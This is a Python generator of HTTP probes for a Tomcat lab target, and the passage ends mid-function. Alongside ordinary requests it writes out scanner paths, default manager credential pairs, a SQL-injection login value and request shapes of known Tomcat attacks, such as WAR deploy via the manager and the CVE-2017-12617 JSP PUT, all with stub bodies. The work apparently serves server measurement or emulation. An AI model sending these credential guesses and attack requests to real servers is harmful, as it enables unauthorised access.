"""The Tomcat probe sets: `tomcat` (compiled) and `tomcat-holdout` (held out).

Target: lab/refs/tomcat-*/ (both personas). `sets()` has the shape of the other sets_*.py
modules. Run on its own to (re)write lab/corpus/tomcat/ and lab/corpus/tomcat-holdout/ with the
generator's own rendering:

    python3 -I lab/tools/corpus/sets_tomcat.py           # write
    python3 -I lab/tools/corpus/sets_tomcat.py --check   # fail if a file would change

Both forms also check that no held-out probe asks what a compiled probe asks, with the rule of
`rsh_lab::corpus::essence` (header names and order, casing of Host, Connection and Expect, and
the headers no server decides on are set aside), and that the two ports are asked alike where
their answers differ or the compiled routes tell them apart (`surface_gaps`): every kept-alive
form (the answer says the connector's `Keep-Alive: timeout=`), every HTTP/1.0 form and every
form of the portal's session pages (whose cookie is `Secure` over TLS) is captured on both, a
form being its request line, Connection, Host, further header names and Authorization value.
`--check` also reads the compiled profiles of profiles/tomcat/ and fails on a route that writes
one connector's timeout and answers on both ports, a drawn-name route of the missing page that
takes a real resource, or a PUT name length without a route (`bundle_gaps`).
The nmap -sV probes need the pinned nmap image
(Docker) or its cached probe file; without it nmap.yaml is left alone, its section of README.md
is listed from that file, and `--check` says that it was not checked.

Nothing here says what the server answers: probes only ask. Every name is either part of the
product (paths of Tomcat's default applications), part of this reference's portal application,
or drawn at random. Persona values are reached through facts of the target.
"""

from __future__ import annotations

import base64
import glob
import json
import os
import re
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from gen_lib import HOST, RC, UA, chunked, probe, rc, recv, req, ri, send, send_hex, shutdown  # noqa: E402

PLAIN = {"transport": "tcp", "service": "http"}
TLS = {"transport": "tls", "service": "https"}

#: Read until quiet (a kept-alive answer) or closed; the same for every form of a request.
QUIET = ri(600, 6000)

#: Connection forms of HTTP/1.1.
CONNS = [("absent", None), ("close", "close"), ("ka", "keep-alive")]

BROWSER_UA = UA
BROWSER_ACCEPT = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
FORM = "Content-Type: application/x-www-form-urlencoded"

#: Every resource asked in every form: Tomcat's default web applications and the portal.
RESOURCES = [
    "/", "/index.jsp", "/favicon.ico", "/tomcat.css", "/tomcat.svg", "/asf-logo-wide.svg", "/bg-nav.png",
    "/bg-upper.png", "/bg-middle.png", "/bg-button.png", "/RELEASE-NOTES.txt",
    "/manager", "/manager/", "/manager/html", "/manager/status", "/manager/text/list", "/manager/jmxproxy/",
    "/manager/images/tomcat.svg", "/manager/css/manager.css",
    "/host-manager", "/host-manager/", "/host-manager/html", "/host-manager/text/list",
    "/docs", "/docs/", "/docs/index.html", "/docs/changelog.html",
    "/examples", "/examples/", "/examples/index.html", "/examples/servlets/",
    "/portal", "/portal/", "/portal/index.jsp", "/portal/products.jsp", "/portal/about.html",
    "/portal/contact.html", "/portal/login.jsp", "/portal/css/site.css", "/portal/js/site.js",
    "/portal/img/logo.svg", "/portal/favicon.ico", "/portal/account/orders.jsp", "/portal/api/status",
    "/portal/api/products",
    "/manager/jmxproxy", "/manager/text", "/manager/status/all", "/manager/html/list",
    "/host-manager/html/add",
]

#: The bytes of the probes that wait for one of the connector's timers (both ports ask them).
IDLE_REQUEST = dict(target="/portal/api/status", conn="keep-alive")
PARTIAL_LINE = "GET / HT"
PARTIAL_HEAD = "GET / HTTP/1.1\r\nHost: {{target.host}}\r\nX-A: 1\r\n"

#: Timing classes (`measure` groups by the class tag). A class that generalises holds one path,
#: so that a class rule the compiler may accept answers only that path.
CLASSES = {
    "/": "root", "/portal/": "portal-home", "/manager/html": "manager-html", "/favicon.ico": "icon",
    "/docs/": "forbidden", "/manager": "manager-redirect", "/portal/api/status": "api",
}

#: Paths scanners and brute-forcers ask (CMS, admin consoles, secrets, other containers).
SCANNER = [
    "/robots.txt", "/sitemap.xml", "/.well-known/security.txt", "/.env", "/.git/config", "/.git/HEAD",
    "/.htaccess", "/.DS_Store", "/web.config", "/backup.zip", "/backup.tar.gz", "/db.sql", "/config.json",
    "/admin", "/admin/", "/admin/index.html", "/administrator/", "/login", "/login.php", "/wp-login.php",
    "/wp-admin/", "/xmlrpc.php", "/phpmyadmin/", "/phpmyadmin/index.php", "/server-status", "/status",
    "/console/", "/actuator", "/actuator/health", "/solr/", "/jenkins/", "/api", "/api/v1/users",
    "/swagger-ui.html", "/v2/api-docs", "/cgi-bin/luci", "/boaform/admin/formLogin", "/HNAP1",
    "/favicon.png", "/apple-touch-icon.png", "/index.html", "/index.php", "/test", "/test.jsp",
    "/shell.jsp", "/cmd.jsp", "/upload", "/upload.jsp", "/WEB-INF/web.xml", "/META-INF/context.xml",
    "/WEB-INF/classes/", "/host-manager/html/add", "/manager/html/list", "/manager/html/upload",
    "/manager/text", "/manager/text/serverinfo", "/manager/status/all", "/manager/index.jsp",
    "/manager/jmxproxy", "/manager/images/", "/manager/WEB-INF/web.xml", "/manager/missing.html",
    "/docs/api/", "/docs/RELEASE-NOTES.txt", "/docs/appdev/", "/examples/jsp/index.html",
    "/examples/jsp/snp/snoop.jsp", "/examples/servlets/servlet/HelloWorldExample",
    "/examples/websocket/index.xhtml", "/portal/admin", "/portal/WEB-INF/web.xml", "/portal/.env",
    "/portal/api", "/portal/api/users", "/portal/account/", "/portal/account", "/portal/css",
    "/portal/css/", "/portal/js/", "/portal/img/", "/portal/login-error.jsp", "/portal/missing.html",
    "/docs/config/", "/docs/config/http.html", "/docs/api/index.html", "/docs/manager-howto.html",
]

#: Scanner paths also asked over TLS with no Connection header and with close (all of SCANNER
#: is asked there with keep-alive: that answer names the connector's timeout).
TLS_SCANNER = [
    "/robots.txt", "/sitemap.xml", "/.env", "/.git/config", "/admin/", "/wp-login.php", "/phpmyadmin/",
    "/server-status", "/actuator/health", "/api/v1/users", "/backup.zip", "/test.jsp", "/index.php",
    "/favicon.png", "/shell.jsp", "/WEB-INF/web.xml", "/manager/text/serverinfo", "/docs/RELEASE-NOTES.txt",
    "/portal/css", "/portal/account", "/portal/missing.html", "/manager/missing.html",
]

#: Paths whose answer may set the session cookie: `Secure` over TLS, not on the plain port.
SESSION_PATHS = ("/portal/login.jsp", "/portal/account", "/portal/j_security_check")


def one(pid, desc, tags, steps_recv=None, **request):
    """One request; read until the server closes or has been quiet for a moment."""
    return probe(pid, desc, tags, send(req(**request)), recv(steps_recv or QUIET))


def R(method, target, conn, version="HTTP/1.1", host=HOST, headers=(), body="", ua=UA, accept="*/*"):
    return dict(method=method, target=target, conn=conn, version=version, host=host, headers=list(headers),
                body=body, ua=ua, accept=accept)


def slug(path: str) -> str:
    out = "".join(c if c.isalnum() else "-" for c in path.lower())
    slugged = "-".join(p for p in out.split("-") if p) or "root"
    return slugged + ("-slash" if path.endswith("/") and path != "/" else "")


def tags_of(path: str, *extra: str) -> list:
    tags = list(extra)
    if path in CLASSES:
        tags.append(f"class:{CLASSES[path]}")
    return tags


# ---------------------------------------------------------------- compiled


def resources(forms: str) -> list:
    """Every resource in every form: the answer may depend on the version, the Connection
    header and the method."""
    P = []
    for path in RESOURCES:
        name = slug(path)
        for cname, conn in CONNS:
            P.append(one(f"get-{cname}-{name}", f"GET {path}, Connection {cname}", tags_of(path, "resource"),
                         **R("GET", path, conn)))
        heads = CONNS[:2] if forms == "plain" else CONNS[1:2]
        for cname, conn in heads:
            P.append(one(f"head-{cname}-{name}", f"HEAD {path}, Connection {cname}", tags_of(path, "resource"),
                         **R("HEAD", path, conn)))
        if forms == "plain":
            for cname, conn in (CONNS[0], CONNS[2]):
                P.append(one(f"get-{cname}-10-{name}", f"GET {path}, HTTP/1.0, Connection {cname}",
                             tags_of(path, "resource", "http10"), **R("GET", path, conn, "HTTP/1.0")))
    return P


#: Resources asked with every kind of Host.
HOSTED = ["/", "/index.jsp", "/tomcat.css", "/manager/html", "/manager/", "/host-manager/html", "/docs/",
          "/examples/", "/portal/", "/portal/login.jsp", "/portal/account/orders.jsp", "/RELEASE-NOTES.txt",
          "/favicon.ico", "/robots.txt"]
OTHER_HOSTS = [("iphost", "198.51.100.77", "an IP address as Host"),
               ("otherhost", "other.example.net", "a name the server does not have"),
               ("nohost", None, "no Host header")]


def hosts() -> list:
    P = []
    for path in HOSTED:
        for hname, host, what in OTHER_HOSTS:
            P.append(one(f"get-close-{hname}-{slug(path)}", f"GET {path} with {what}", tags_of(path, "host"),
                         **R("GET", path, "close", host=host)))
        P.append(one(f"get-absent-iphost-{slug(path)}", f"GET {path} with an IP address as Host, no Connection",
                     tags_of(path, "host"), **R("GET", path, None, host="198.51.100.77")))
        for cname, conn in (CONNS[0], CONNS[2]):
            P.append(one(f"get-{cname}-10-nohost-{slug(path)}",
                         f"GET {path}, HTTP/1.0 without Host, Connection {cname}", tags_of(path, "host", "http10"),
                         **R("GET", path, conn, "HTTP/1.0", host=None)))
    return P


def browsers() -> list:
    """Requests as a browser, curl and common libraries make them."""
    firefox = ["Accept-Language: en-GB,en;q=0.5", "Accept-Encoding: gzip, deflate, br", "Upgrade-Insecure-Requests: 1"]
    P = []
    for path in ["/", "/portal/", "/portal/login.jsp", "/manager/html", "/docs/", "/favicon.ico"]:
        P.append(one(f"browser-{slug(path)}", f"GET {path} as a browser asks", tags_of(path, "client"),
                     **R("GET", path, "keep-alive", headers=firefox, accept=BROWSER_ACCEPT)))
        P.append(one(f"curl-{slug(path)}", f"GET {path} as curl asks", tags_of(path, "client"),
                     **R("GET", path, None, ua="curl/8.17.0")))
        P.append(one(f"gzip-{slug(path)}", f"GET {path} accepting gzip", tags_of(path, "client"),
                     **R("GET", path, "close", headers=["Accept-Encoding: gzip"])))
    P.append(one("scanner-ua-root", "GET / with a scanner user agent", tags_of("/", "client"),
                 **R("GET", "/", "close", ua="Mozilla/5.0 zgrab/0.x")))
    P.append(one("cookie-root", "GET / with cookies of another site", tags_of("/", "client"),
                 **R("GET", "/", "close", headers=["Cookie: session=0123456789abcdef; theme=dark"])))
    P.append(one("forwarded-root", "GET / with forwarding headers", tags_of("/", "client"),
                 **R("GET", "/", "close", headers=["X-Forwarded-For: 203.0.113.9", "X-Real-IP: 203.0.113.9"])))
    P.append(one("referer-css", "A stylesheet with a referrer", ["client"],
                 **R("GET", "/tomcat.css", "keep-alive", headers=["Referer: http://{{target.host}}/"])))
    P.append(probe("keepalive-page-assets", "A page and two of its files on one connection", ["client", "keepalive"],
                   send(req(target="/", conn="keep-alive")), recv(ri(900, 8000)),
                   send(req(target="/tomcat.css", conn="keep-alive")), recv(ri(900, 8000)),
                   send(req(target="/favicon.ico", conn="close")), recv(RC)))
    P.append(probe("keepalive-portal", "The portal and two of its files on one connection", ["client", "keepalive"],
                   send(req(target="/portal/", conn="keep-alive")), recv(ri(900, 8000)),
                   send(req(target="/portal/css/site.css", conn="keep-alive")), recv(ri(900, 8000)),
                   send(req(target="/portal/js/site.js", conn="close")), recv(RC)))
    P.append(probe("keepalive-three-then-auth", "Requests of the default pages and the manager on one connection",
                   ["client", "keepalive"],
                   send(req(target="/", conn="keep-alive")), recv(ri(900, 8000)),
                   send(req(target="/manager/html", conn="keep-alive")), recv(ri(900, 8000)),
                   send(req(target="/manager/html", conn="close", headers=["Authorization: Basic YWRtaW46YWRtaW4="])),
                   recv(RC)))
    P.append(probe("keepalive-idle-close", "A kept-alive connection left idle until the server closes it",
                   ["client", "keepalive", "class:idle"],
                   send(req(**IDLE_REQUEST)), recv(rc(30000))))
    return P


def missing() -> list:
    """Paths the server does not have: what scanners ask, and names drawn anew."""
    P = []
    for path in SCANNER:
        name = slug(path)
        P.append(one(f"scan-get-absent-{name}", f"GET {path}", ["scanner"], **R("GET", path, None)))
        P.append(one(f"scan-get-close-{name}", f"GET {path}, Connection close", ["scanner"], **R("GET", path, "close")))
        P.append(one(f"scan-get-ka-{name}", f"GET {path}, keep-alive", ["scanner"], **R("GET", path, "keep-alive")))
    # The compiled profile answers a miss with the page of /index.html: its HTTP/1.0 forms too.
    for cname, conn in (CONNS[0], CONNS[2]):
        P.append(one(f"scan-get-{cname}-10-index-html", f"GET /index.html, HTTP/1.0, Connection {cname}",
                     ["scanner", "http10"], **R("GET", "/index.html", conn, "HTTP/1.0")))
    for path in SCANNER[:12] + ["/manager/html/list", "/portal/missing.html"]:
        P.append(one(f"scan-head-close-{slug(path)}", f"HEAD {path}", ["scanner"], **R("HEAD", path, "close")))
    # A route compiled from a drawn name answers every name of that shape, so the shapes without
    # an extension take a length no real path has: at 8 characters they took /examples/ and
    # /manager/jmxproxy asked with a query.
    shapes = [
        ("plain", "/{{rand.alnum:13}}"), ("html", "/{{rand.alnum:8}}.html"), ("jsp", "/{{rand.alnum:8}}.jsp"),
        ("php", "/{{rand.alnum:8}}.php"), ("slash", "/{{rand.alnum:13}}/"), ("portal", "/portal/{{rand.alnum:8}}"),
    ]
    for sname, path in shapes:
        for cname, conn in CONNS:
            P.append(one(f"rand-get-{cname}-{sname}", f"GET a drawn name ({sname}), Connection {cname}",
                         ["class:notfound"], **R("GET", path, conn)))
        P.append(one(f"rand-head-close-{sname}", f"HEAD a drawn name ({sname})", ["class:notfound"],
                     **R("HEAD", path, "close")))
    for sname, path in [("manager", "/manager/{{rand.alnum:13}}"), ("docs", "/docs/{{rand.alnum:8}}"),
                        ("examples", "/examples/{{rand.alnum:8}}.jsp"), ("host", "/host-manager/{{rand.alnum:8}}")]:
        for cname, conn in CONNS:
            P.append(one(f"rand-get-{cname}-{sname}", f"GET a drawn name under {sname}, Connection {cname}",
                         ["scanner"], **R("GET", path, conn)))
    return P


#: Resources asked with a query for GET and HEAD.
QUERY_HEAD = ["/", "/index.jsp", "/favicon.ico", "/tomcat.css", "/portal/", "/portal/about.html",
              "/portal/css/site.css", "/manager/html", "/docs/", "/portal/api/status"]

#: Resources whose answer to a query is not the answer of the bare path: a redirect writes the
#: query into its Location, and the protected page starts a session. Their queries are not
#: asked, and the profile answers them with the miss page (README.md of the profile).
QUERY_OTHER = {"/manager", "/host-manager", "/docs", "/examples", "/portal", "/portal/account/orders.jsp"}


#: Resources asked with every method, and with POST also with a query.
METHOD_TARGETS = ["/", "/portal/", "/manager/html", "/portal/css/site.css", "/portal/login.jsp", "/favicon.ico",
                  "/docs/", "/portal/api/status", "/RELEASE-NOTES.txt"]


def queries() -> list:
    """Every resource asked with a query it has no use for, in two shapes of drawn names: a
    path and method answered to both as the bare path is takes any query (the compiler's
    rule). HEAD is asked in the two connection forms its bare paths are captured with."""
    P = []
    for path in QUERY_HEAD + [p for p in RESOURCES if p not in QUERY_HEAD and p not in QUERY_OTHER]:
        for shape, q in (("pair", "?{{rand.alnum:3}}={{rand.digits:4}}"), ("word", "?{{rand.hex:8}}")):
            for cname, conn in CONNS:
                P.append(one(f"query-get-{cname}-{shape}-{slug(path)}",
                             f"GET {path} with a query nobody knows ({shape}), Connection {cname}",
                             tags_of(path, "query"), **R("GET", path + q, conn)))
        for shape, q in (("pair", "?{{rand.alnum:3}}={{rand.digits:4}}"), ("word", "?{{rand.hex:8}}")):
            for cname, conn in CONNS[:2]:
                pid = f"{cname}-{slug(path)}" if shape == "pair" and cname == "close" else f"{cname}-{shape}-{slug(path)}"
                P.append(one(f"query-head-{pid}", f"HEAD {path} with a query ({shape}), Connection {cname}",
                             tags_of(path, "query"), **R("HEAD", path + q, conn)))
    for path in METHOD_TARGETS:
        for shape, q in (("pair", "?{{rand.alnum:3}}={{rand.digits:4}}"), ("word", "?{{rand.hex:8}}")):
            for cname, conn in CONNS:
                P.append(one(f"query-post-{cname}-{shape}-{slug(path)}",
                             f"POST {path} with a query ({shape}), Connection {cname}", tags_of(path, "query"),
                             **R("POST", path + q, conn, headers=[FORM], body="name=test&value=1")))
    return P


def methods() -> list:
    P = []
    for path in METHOD_TARGETS:
        for method in ("OPTIONS", "PUT", "DELETE", "TRACE", "PATCH"):
            body = "a=1" if method in ("PUT", "PATCH") else ""
            headers = [FORM] if body else []
            P.append(one(f"{method.lower()}-close-{slug(path)}", f"{method} {path}", tags_of(path, "method"),
                         **R(method, path, "close", headers=headers, body=body)))
        for cname, conn in CONNS:
            P.append(one(f"post-{cname}-{slug(path)}", f"POST {path}, Connection {cname}", tags_of(path, "method"),
                         **R("POST", path, conn, headers=[FORM], body="name=test&value=1")))
        for cname, conn in (CONNS[0], CONNS[2]):
            P.append(one(f"options-{cname}-{slug(path)}", f"OPTIONS {path}, Connection {cname}",
                         tags_of(path, "method"), **R("OPTIONS", path, conn)))
    for name, method, target in [
        ("foobar-root", "FOOBAR", "/"), ("foobar-manager", "FOOBAR", "/manager/html"),
        ("connect-host", "CONNECT", "{{target.host}}:80"), ("connect-external", "CONNECT", "example.org:443"),
        ("options-star", "OPTIONS", "*"), ("lower-get", "get", "/"), ("propfind-root", "PROPFIND", "/"),
        ("debug-root", "DEBUG", "/"), ("put-shell", "PUT", "/shell.jsp"), ("put-shell-slash", "PUT", "/probe.jsp/"),
        ("delete-shell", "DELETE", "/shell.jsp"), ("mkcol", "MKCOL", "/upload/"),
        ("search", "SEARCH", "/"), ("put-portal", "PUT", "/portal/up.txt"),
    ]:
        body = "x" if method in ("PUT",) else ""
        headers = [FORM] if body else []
        P.append(one(name, f"{method} {target}", ["method"], **R(method, target, "close", headers=headers, body=body)))
    P.append(one("post-root-cl0", "POST / with Content-Length: 0", ["method", "class:root"],
                 **R("POST", "/", "close", headers=["Content-Length: 0"])))
    P.append(one("post-root-chunked", "POST / with a chunked body", ["method", "class:root"],
                 **R("POST", "/", "close", headers=[FORM, "Transfer-Encoding: chunked"], body=chunked("a=1"))))
    P.append(one("post-root-expect", "POST / with Expect: 100-continue", ["method", "class:root"],
                 **R("POST", "/", "close", headers=[FORM, "Expect: 100-continue"], body="a=1")))
    P.append(one("get-root-expect-unknown", "GET / with an expectation nobody has", ["method", "class:root"],
                 **R("GET", "/", "close", headers=["Expect: x-unknown"])))
    P.append(one("put-manager-text-deploy", "PUT a web application to the manager text interface, no credentials",
                 ["method"], **R("PUT", "/manager/text/deploy?path=/probe", "close",
                                 headers=["Content-Type: application/octet-stream"], body="PK")))
    return P


def basic(user: str, password: str) -> str:
    return "Authorization: Basic " + base64.b64encode(f"{user}:{password}".encode()).decode()


#: Credential pairs brute-force tools try against the manager (all wrong on this reference).
PAIRS = [
    ("admin", "admin"), ("admin", "password"), ("admin", ""), ("admin", "tomcat"), ("tomcat", "tomcat"),
    ("tomcat", "s3cret"), ("tomcat", "password"), ("tomcat", "admin"), ("manager", "manager"), ("root", "root"),
    ("role1", "role1"), ("both", "tomcat"), ("admin", "s3cret"), ("QCC", "QLogic66"), ("j2deployer", "j2deployer"),
]

#: Other things an Authorization header holds.
ODD_AUTH = [
    ("empty", "Authorization: Basic"), ("not-base64", "Authorization: Basic !!!not*base64%%%"),
    ("lower-scheme", "Authorization: basic YWRtaW46YWRtaW4="), ("bearer", "Authorization: Bearer abcdef0123456789"),
    ("digest", 'Authorization: Digest username="admin", realm="x", nonce="y", uri="/manager/html", response="z"'),
    ("no-colon", "Authorization: Basic dG9tY2F0"),
    ("long", "Authorization: Basic " + base64.b64encode(b"admin:" + b"A" * 1500).decode()),
]


def manager() -> list:
    P = []
    for i, (user, password) in enumerate(PAIRS):
        cname, conn = CONNS[i % 3]
        P.append(one(f"auth-{i:02d}-{slug(user)}", f"GET /manager/html with a wrong password ({user}), "
                     f"Connection {cname}", tags_of("/manager/html", "login"),
                     **R("GET", "/manager/html", conn, headers=[basic(user, password)])))
    for cname, conn in CONNS:
        P.append(one(f"auth-rand16-{cname}", f"GET /manager/html with drawn credentials, Connection {cname}",
                     tags_of("/manager/html", "login"),
                     **R("GET", "/manager/html", conn, headers=["Authorization: Basic {{rand.alnum:16}}"])))
        P.append(one(f"auth-rand24-{cname}", f"GET /manager/html with longer drawn credentials, Connection {cname}",
                     tags_of("/manager/html", "login"),
                     **R("GET", "/manager/html", conn, headers=["Authorization: Basic {{rand.alnum:24}}"])))
    for name, header in ODD_AUTH:
        P.append(one(f"auth-{name}", f"GET /manager/html with an {name} Authorization header",
                     tags_of("/manager/html", "login"), **R("GET", "/manager/html", "close", headers=[header])))
    for path in ["/manager/status", "/manager/text/list", "/manager/jmxproxy/", "/manager/html/list"]:
        for i, (user, password) in enumerate(PAIRS[:5]):
            cname, conn = CONNS[i % 3]
            P.append(one(f"auth-{slug(path)}-{i:02d}", f"GET {path} with a wrong password ({user})", ["login"],
                         **R("GET", path, conn, headers=[basic(user, password)])))
        P.append(one(f"auth-{slug(path)}-rand", f"GET {path} with drawn credentials", ["login"],
                     **R("GET", path, "close", headers=["Authorization: Basic {{rand.alnum:16}}"])))
    for name, method in [("head", "HEAD"), ("post", "POST"), ("options", "OPTIONS")]:
        P.append(one(f"auth-{name}-html", f"{method} /manager/html with a wrong password", ["login"],
                     **R(method, "/manager/html", "close", headers=[basic("admin", "admin")])))
    P.append(one("auth-10-absent", "HTTP/1.0 with a wrong password, no Connection header",
                 tags_of("/manager/html", "login"),
                 **R("GET", "/manager/html", None, "HTTP/1.0", headers=[basic("tomcat", "tomcat")])))
    P.append(one("auth-host-manager", "Host manager with a wrong password", ["login"],
                 **R("GET", "/host-manager/html", "close", headers=[basic("admin", "admin")])))
    P.append(probe("auth-two-on-one-connection", "Two wrong passwords on one connection", ["login", "keepalive"],
                   send(req(target="/manager/html", conn="keep-alive", headers=[basic("tomcat", "tomcat")])),
                   recv(ri(900, 8000)),
                   send(req(target="/manager/html", conn="close", headers=[basic("tomcat", "s3cret")])), recv(RC)))
    return P


LOGIN_URL = "/portal/j_security_check"


def login_body(user: str, password: str) -> str:
    return f"j_username={user}&j_password={password}"


def fact_login(pid, desc, tags, conn, user: str, password: str):
    """A form whose length is known only when the probe runs (it holds a persona fact)."""
    body = "{{begin:body}}" + login_body(user, password) + "{{end:body}}"
    return one(pid, desc, tags,
               **R("POST", LOGIN_URL, conn, headers=[FORM, "Content-Length: {{len:body}}"], body=body))


def portal() -> list:
    P = []
    login = ["login", "class:login-form"]
    for cname, conn in CONNS:
        P.append(one(f"login-drawn-{cname}", f"Failed login with a drawn user name, Connection {cname}", login,
                     **R("POST", LOGIN_URL, conn, headers=[FORM],
                         body=login_body("{{rand.alnum:8}}", "{{rand.alnum:12}}"))))
        P.append(one(f"login-drawn-long-{cname}", f"Failed login with longer drawn values, Connection {cname}", login,
                     **R("POST", LOGIN_URL, conn, headers=[FORM],
                         body=login_body("{{rand.alnum:14}}", "{{rand.alnum:20}}"))))
        for i in range(3):
            P.append(fact_login(f"login-account-{i}-{cname}", f"Wrong password for account {i}, Connection {cname}",
                                login, conn, f"{{{{fact.users.logins.{i}}}}}", "{{rand.alnum:10}}"))
    for name, body in [
        ("empty-both", login_body("", "")), ("no-password", "j_username=admin"), ("no-fields", "x=1"),
        ("empty-body", ""), ("admin", login_body("admin", "admin")), ("sql", login_body("%27+OR+1%3D1--", "x")),
        ("long", login_body("a" * 300, "b" * 300)), ("remember", login_body("admin", "admin") + "&remember=on"),
    ]:
        headers = [FORM] if body else ["Content-Length: 0"]
        P.append(one(f"login-{name}", f"Failed login ({name})", login,
                     **R("POST", LOGIN_URL, "close", headers=headers, body=body)))
    for cname, conn in CONNS:
        P.append(one(f"login-get-{cname}", f"GET of the login action, Connection {cname}", ["login"],
                     **R("GET", LOGIN_URL, conn)))
    P.append(one("login-head", "HEAD of the login action", ["login"], **R("HEAD", LOGIN_URL, "close")))
    for path in ["/portal/account/orders.jsp", "/portal/account/", "/portal/account/invoices.jsp"]:
        for cname, conn in CONNS:
            P.append(one(f"protected-{cname}-{slug(path)}", f"A protected page without a session, Connection {cname}",
                         ["session"], **R("GET", path, conn)))
        P.append(one(f"protected-stale-{slug(path)}", "A protected page with a session the server does not have",
                     ["session"], **R("GET", path, "close", headers=["Cookie: JSESSIONID=0123456789ABCDEF0123456789ABCDEF"])))
    P.append(one("protected-basic-orders", "A protected page with Basic credentials", ["session"],
                 **R("GET", "/portal/account/orders.jsp", "close", headers=[basic("admin", "admin")])))
    P.append(one("protected-post-orders", "POST to a protected page", ["session"],
                 **R("POST", "/portal/account/orders.jsp", "close", headers=[FORM], body="a=1")))
    P.append(probe("session-login-flow", "The protected page, then a failed login with the session it set",
                   ["session", "keepalive"],
                   send(req(target="/portal/account/orders.jsp", conn="keep-alive")),
                   recv({"until": "idle", "idle_ms": 900, "timeout_ms": 8000,
                         "extract": {"sid": "(?m)^Set-Cookie: JSESSIONID=([0-9A-F]+)"}}),
                   send(req(method="POST", target=LOGIN_URL, headers=["Cookie: JSESSIONID={{var.sid}}", FORM],
                            body="j_username=jdoe&j_password=letmein", conn="close")), recv(RC)))
    return P


#: The class of an attack family where it is not the family's name. The compiler tries the
#: families of one size in the order of their class names, and a family of the plain port must
#: come before its TLS twin ("tls-" + name): see `TLS_PREFIX` and `order_gaps`.
FAMILY_CLASS = {"war-upload": "html-upload", "war-upload-nonce": "html-upload-nonce"}

#: Lengths of the drawn JSP names of the CVE-2017-12617 request beside 5: a route compiled from
#: a drawn name answers names of exactly that length.
PUT_NAME_LENGTHS = (1, 2, 3, 4, 6, 7, 8, 9, 10, 11, 12)


def attacks() -> list:
    """The requests the best-known Tomcat attacks send, with drawn names: the manager's text
    interface and upload form, the JMX proxy, the host manager, a JSP written with PUT. A family
    whose path is the same in every member can give a class rule; a drawn path segment can only
    be compiled for names of the drawn length."""
    P = []
    creds = [("none", []), ("drawn", ["Authorization: Basic {{rand.alnum:16}}"]),
             ("pair", [basic("tomcat", "s3cret")])]
    upload = ('--x\r\nContent-Disposition: form-data; name="deployWar"; filename="{{rand.alnum:8}}.war"\r\n'
              "Content-Type: application/octet-stream\r\n\r\nPK\r\n--x--\r\n")
    families = [
        ("deploy-put", "PUT", "/manager/text/deploy?path=/{{rand.alnum:6}}",
         ["Content-Type: application/octet-stream"], "PK"),
        ("deploy-war", "GET", "/manager/text/deploy?path=/{{rand.alnum:6}}&war=file:/tmp/{{rand.alnum:8}}.war",
         [], ""),
        ("war-upload", "POST", "/manager/html/upload", ["Content-Type: multipart/form-data; boundary=x"], upload),
        # The form of the HTML interface posts with its CSRF token in the query.
        ("war-upload-nonce", "POST", "/manager/html/upload?org.apache.catalina.filters.CSRF_NONCE={{rand.hex:32}}",
         ["Content-Type: multipart/form-data; boundary=x"], upload),
        ("jmxproxy", "GET", "/manager/jmxproxy/?qry={{rand.alnum:6}}:type={{rand.alnum:5}}", [], ""),
        ("host-add", "GET", "/host-manager/text/add?name={{rand.alnum:6}}", [], ""),
    ]
    for family, method, target, headers, body in families:
        for cname, conn in CONNS:
            for kind, auth in creds:
                P.append(one(f"{family}-{cname}-{kind}", f"{method} {target}, credentials {kind}, Connection {cname}",
                             ["attack", f"class:{FAMILY_CLASS.get(family, family)}"],
                             **R(method, target, conn, headers=auth + headers, body=body)))
    for name, method, target in [
        ("put-jsp-slash", "PUT", "/{{rand.alnum:5}}.jsp/"), ("put-jsp", "PUT", "/{{rand.alnum:5}}.jsp"),
        ("put-txt", "PUT", "/{{rand.alnum:5}}.txt"), ("delete-jsp", "DELETE", "/{{rand.alnum:5}}.jsp"),
    ]:
        for cname, conn in CONNS:
            P.append(one(f"drawn-{name}-{cname}", f"{method} {target}, Connection {cname}", ["attack"],
                         **R(method, target, conn, body="x" if method == "PUT" else "")))
    for n in PUT_NAME_LENGTHS:
        target = f"/{{{{rand.alnum:{n}}}}}.jsp/"
        for cname, conn in CONNS:
            P.append(one(f"drawn-put-jsp-slash-{n}-{cname}", f"PUT {target}, Connection {cname}", ["attack"],
                         **R("PUT", target, conn, body="x")))
    return P


def timers() -> list:
    """The waits of the plain port asked of the TLS connector, whose connectionTimeout is another
    one: the connection is still open after 40 s, and closed within 75 s."""
    waits = [("keepalive-idle", "A kept-alive connection left idle", req(**IDLE_REQUEST)),
             ("partial-request-line", "Half a request line, then silence", PARTIAL_LINE),
             ("partial-headers", "A request head that never ends", PARTIAL_HEAD)]
    P = [probe(f"{pid}-open", f"{desc}: still open after 40 s", ["extra", "timeout"], send(data), recv(rc(40000)))
         for pid, desc, data in waits]
    P += [probe(f"{pid}-close", f"{desc}: until the server closes", ["extra", "timeout"], send(data),
                recv(rc(75000))) for pid, desc, data in waits if pid != "partial-request-line"]
    return P


# ---------------------------------------------------------------- the two ports


#: Headers that do not make a request another form: what they hold is already part of the form,
#: or no compiled route asks for them.
PLAIN_HEADERS = {"host", "connection", "content-length", "user-agent", "accept"}

#: The HTTP/1.0 requests of nmap -sV (the payloads of nmap.yaml) that no other probe sends over
#: TLS: a version scan of the TLS port sends them inside TLS.
NMAP_REQUESTS = [("options", "OPTIONS / HTTP/1.0\r\n\r\n"),
                 ("fourohfour", "GET /nice%20ports%2C/Tri%6Eity.txt%2ebak HTTP/1.0\r\n\r\n")]

#: The limit probes whose answer the TLS connector gives differently (400 where the plain port
#: says 414, another page), asked there as well.
TLS_LIMITS = {"uri-7900", "uri-8300", "header-7900", "header-8300", "header-lines-100", "header-lines-101",
              "uri-long", "header-long"}


def form_of(p: dict):
    """(method, target, version, Connection, kind of Host, further header names, Authorization) of
    a probe that sends one request."""
    sends = [v for k, v in p["steps"] if k == "send"]
    if len(sends) != 1:
        return None
    lines = sends[0].partition("\r\n\r\n")[0].split("\r\n")
    words = lines[0].split(" ")
    if len(words) != 3 or not words[2].startswith("HTTP/1."):
        return None
    headers = dict((n.lower(), v.strip()) for n, _, v in (l.partition(":") for l in lines[1:]))
    host = headers.get("host")
    kind = "none" if host is None else "name" if host == "{{target.host}}" else host
    others = tuple(sorted(set(headers) - PLAIN_HEADERS))
    return (words[0], words[1], words[2], headers.get("connection", "").lower(), kind, others,
            headers.get("authorization", ""))


def told_apart(form: tuple) -> bool:
    """Whether this form must be captured on both ports: a kept-alive answer says the connector's
    timeout, a session cookie set over TLS is `Secure`, and an HTTP/1.0 request with no
